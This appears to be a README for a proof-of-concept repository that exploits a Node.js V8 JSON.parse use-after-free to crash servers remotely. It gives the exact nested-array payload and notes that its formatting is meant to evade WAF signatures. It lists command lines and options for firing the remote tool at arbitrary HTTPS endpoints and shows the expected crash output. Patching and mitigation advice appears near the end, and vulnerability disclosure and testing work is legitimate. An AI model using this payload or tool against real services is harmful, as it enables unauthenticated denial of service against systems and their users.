# 🧨 ParseFall

A proof-of-concept for **CVE-2026-143945** — the Node.js V8 JSON parser bug
that shipped between **26.0.0** and **26.15.0** and was fixed in **26.15.1**.

The interesting part isn't that a malformed JSON document crashes Node. It's
*when* it crashes: **inside `JSON.parse()`, before the `SyntaxError` ever
reaches your `catch` block** 💥. The damage is already done by the time your
error handler runs.

⚠️ **For authorised testing and research only.** Use only against systems you
own or have explicit written permission to test.

---

## 📂 What's here

| Path | What it does |
| :--- | :--- |
| 🧪 `poc/local_poc.js` | Runs the payload against your local Node, shows the type confusion |
| 🖥️ `poc/http-target.js` | A tiny Express-free HTTP server that JSON-parses request bodies |
| 🚀 `poc/remote_poc.py` | Sends the payload over the wire to an HTTP endpoint |
| 📖 `doc/technical-analysis.md` | Deep dive on the `HandleScope` use-after-free |

⚠️ Node.js `26.15.0` and `26.15.1` tarballs are not committed (see `.gitignore`);
grab them from `nodejs.org/dist/` if you want to reproduce locally.

---

## 📋 Prerequisites

- **Node.js 26.0.0 – 26.15.0** (vulnerable build) — or **26.15.1+** (fixed) for comparison
- **Python 3** (standard library only) — no `pip install` needed

**Step 1 — Download a vulnerable Node build 📦**

    curl -O https://nodejs.org/dist/v26.15.0/node-v26.15.0-linux-x64.tar.xz
    tar xf node-v26.15.0-linux-x64.tar.xz

Optional — grab the fixed build to compare:

    curl -O https://nodejs.org/dist/v26.15.1/node-v26.15.1-linux-x64.tar.xz
    tar xf node-v26.15.1-linux-x64.tar.xz

---

## ⚡ Quick Start — How to use the PoC

### 1. Local Demonstration (Type Confusion) 🧪

Run the local PoC on your vulnerable build:

    ./node-v26.15.0-linux-x64/bin/node poc/local_poc.js

You can also specify a custom nesting depth (default is `10000`, threshold is `~7200`):

    ./node-v26.15.0-linux-x64/bin/node poc/local_poc.js 12000

**Expected output on a vulnerable build (`26.15.0`) 🔴:**

    [*] Node v26.15.0 | V8 14.6
    [*] Payload depth: 10000 (threshold: ~7200)
    [1] JSON.parse threw: SyntaxError — caught (this is NOT the bug)
    [2] split('\n') on reused string:
        typeof   = string
        isArray  = false
        length   = 3

    [!] VULNERABLE: String.prototype.split() returned a non-Array value.
        The V8 heap is corrupted. This is the type confusion.

**Expected output on a fixed build (`26.15.1`) 🟢:**

    [+] split() returned a proper Array — build appears FIXED.

The `length = 3` on the vulnerable build is the giveaway 🕵️. The corrupted value
reads the first three characters of the payload (`[1,`) and treats that as the
string length. On the fixed build, the same call returns `10001` (the real array
element count).

---

### 2. Remote DoS Trigger 🚀

**Terminal A** — Start the intentionally vulnerable target server:

    ./node-v26.15.0-linux-x64/bin/node poc/http-target.js

Expected output:

    [target] listening on 127.0.0.1:18080 — node v26.15.0
    [target] NOTE: this server is only vulnerable on Node 26.0.0 .. 26.15.0

**Terminal B** — Send the exploit payload:

    python3 poc/remote_poc.py 127.0.0.1 18080

**Expected output on a vulnerable target 🔴:**

    [*] target  http://127.0.0.1:18080/
    [*] payload 40002 bytes, depth 10000
    [*] request completed in 0.02s
    [!] target connection FAILED: connection closed with no response
        -> consistent with a crash (DoS). Verify the process is gone / restarts.

In **Terminal A**, the server will crash with a V8 fatal error (such as
`FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a native context`)
followed by `segmentation fault` or `IOT instruction` 💀.

**Expected output on a patched target 🟢:**

    [+] target RESPONDED  (HTTP response: 'HTTP/1.1 400 Bad Request')
        -> no crash from this request. The endpoint may not reuse the
           parsed body, may run a patched build, or a proxy may absorb it.

---

### 3. Safe Dry-Run (Preview Payload) 🔍

Before sending anything over a network, you can inspect the payload size and
shape without sending a single byte:

    python3 poc/remote_poc.py 127.0.0.1 18080 --dry-run

Expected output:

    [*] target  http://127.0.0.1:18080/
    [*] payload 40002 bytes, depth 10000
    [*] dry-run: nothing sent

---

### 4. Testing a Remote / HTTPS Endpoint 🌐

If you are testing an authorised endpoint over HTTPS with a custom path:

    python3 poc/remote_poc.py example.internal 443 --tls --path /api/json

Or with a higher nesting depth and longer timeout:

    python3 poc/remote_poc.py example.internal 443 --tls --path /api/json --depth 15000 --timeout 15

---

## 🛠️ CLI Reference

### `poc/remote_poc.py`

    python3 remote_poc.py <host> <port> [options]

    Arguments:
      host                  Target hostname or IP
      port                  Target TCP port

    Options:
      --path PATH           HTTP path to POST to          (default: /)
      --depth N             JSON nesting depth            (default: 10000)
      --tls                 Use TLS for HTTPS targets
      --timeout N           Socket timeout in seconds     (default: 10)
      --dry-run             Print payload shape, send nothing

### `poc/local_poc.js`

    node local_poc.js [depth]      # default: 10000

### `poc/http-target.js`

    node http-target.js [port]     # default: 18080 (binds 127.0.0.1)

---

## 🧬 The payload, explained

It's `'[1,\n'` repeated ten thousand times, followed by `'1]'`:

    [1,
    [1,
    [1,
      ... x 10000 ...
    1]

Three properties matter:

1. 🔁 **`[1,`** — every `[` opens an array that expects another element. The
   parser recurses one level deeper on each iteration.
2. 🥷 **`\n`** — a newline between elements. Doesn't change semantics; makes
   the payload look less like a WAF signature.
3. 💣 **`1]`** — closes the innermost array but leaves the other 9,999 open.
   `JSON.parse()` throws `SyntaxError` at the end.

Ten thousand is a safe default. The empirical threshold sits around **7,200** —
below that, the error path doesn't leave enough unwinding state to trigger the
bug. Above it, the crash becomes reliable 📈.

---

## 🌐 What the remote PoC shows

When the target is vulnerable 🔴, the response is either empty (connection
closed mid-request) or a `400` with a JSON body that reports
`parts_isArray: false`. The server process is gone — you'll see a V8 fatal
error in its terminal, then a segfault or `IOT instruction`.

When the target is patched 🟢, you get a `400` with `parts_isArray: true`.
Server stays up.

A third outcome is possible: the request **hangs** and curl eventually times
out ⏳. That's an event-loop wedge, not a clean crash — still a valid DoS, just
a different one. On the vulnerable build, all three outcomes show up across
repeated runs; the distribution depends on heap state at the moment of the
corrupting request.

---

## 🎯 Scope — what this PoC does and doesn't do

**✅ Does**:

- Trigger the use-after-free in V8's `HandleScope` management
- Cause a remote crash (DoS) with a single unauthenticated request
- Show the type confusion locally — `split()` returning a `String` where an
  `Array` is expected
- Work against any endpoint that calls `JSON.parse()` on the request body
  and reuses the string afterwards

**❌ Doesn't**:

- Achieve remote code execution

There **is** a working RCE 🔓. The Node.js team reproduced it privately and
credited the reporter. It requires:

- 🔄 An endpoint that echoes the parsed JSON back in its response (to control
  response size and leak addresses)
- 🎯 Adaptation to the exact target binary — the offsets and heap-grooming
  sequence are build-specific
- 🛡️ No reverse proxy in front (nginx blocks the demonstrated RCE, though not
  the crash)

That exploit has not been released. Everything in this repository is
publicly derivable from the advisory, the fix commit, and black-box testing.

---

## 🩺 If you run Node.js in production

**Patch.** Upgrade to **26.15.1 or later** 🚑. That's the only complete fix.

If you can't patch right away:

- 🧱 **Cap JSON depth at the proxy.** nginx, Envoy, Cloudflare, and AWS WAF all
  support body parsers that can reject deeply nested JSON before it reaches
  Node. A 100-level cap blocks this payload entirely.
- 📏 **Cap request body size.** The payload is ~40 KB at depth 10,000. A 64 KB
  body limit doesn't block the attack but limits how deep an attacker can go.
- 🚦 **Rate-limit malformed JSON.** Legitimate clients don't send
  `Content-Length: 40000` with 10,000 `[` characters. Alert on it.

⛔ **Don't** rely on `try/catch` around `JSON.parse()`. The corruption happens
inside V8 — the `SyntaxError` arrives after the heap is already damaged.

### 🚨 Signs you've been hit

- Node process exits with `SIGSEGV` (139) or `SIGILL` (132) under normal load
- Stderr shows `FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a native context`
- Event loop stops responding, then recovers after a supervisor restart
- A log line showing a request body with thousands of consecutive `[` or `{`

---

## 🔧 Troubleshooting

| Symptom | Likely cause | Fix |
| :--- | :--- | :--- |
| `local_poc.js` prints `isArray=true` on 26.15.0 | Depth too low, or patched binary | Use `depth 10000`; verify `node -v` |
| `remote_poc.py` says `RESPONDED 200 OK` | Endpoint doesn't reuse the body, or patched | Try another JSON path; check Node version |
| `remote_poc.py` says `connect failed` | Server not running or wrong port | Start `http-target.js` first |
| Target hangs instead of crashing | Event loop wedged (also DoS) | Restart target; hang is a valid outcome |
| Python `SyntaxError` on startup | File line breaks lost on copy/paste | Re-download or copy raw file |

---

## 📚 Further reading

- 📄 **Node.js advisory**:
  https://nodejs.org/en/blog/vulnerability/december-2026-json-parse-vulnerability
- 🆔 **CVE record**:
  https://www.cve.org/CVERecord?id=CVE-2026-143945
- 🔧 **V8 fix**:
  `c00d450dc6098c50b94569ec8ae8a5c0ca77cb7f`
  (search for `EXPECT_RETURN_ON_ERROR` in `src/json/json-parser.cc`)
- ⬇️ **Node.js 26.15.1 download**:
  https://nodejs.org/dist/v26.15.1/

---

## ⚖️ Use it responsibly

⚠️ This is a working DoS tool. Pointing it at a host you don't own or don't
have written authorisation for is illegal in most places — U.S. CFAA, UK
Computer Misuse Act, Pakistan PECA 2016, and equivalents elsewhere.

The authors take no responsibility for misuse 🛑. If you're testing a service
you're responsible for, use `--dry-run` first to confirm the payload shape,
then run against a staging instance, not production.
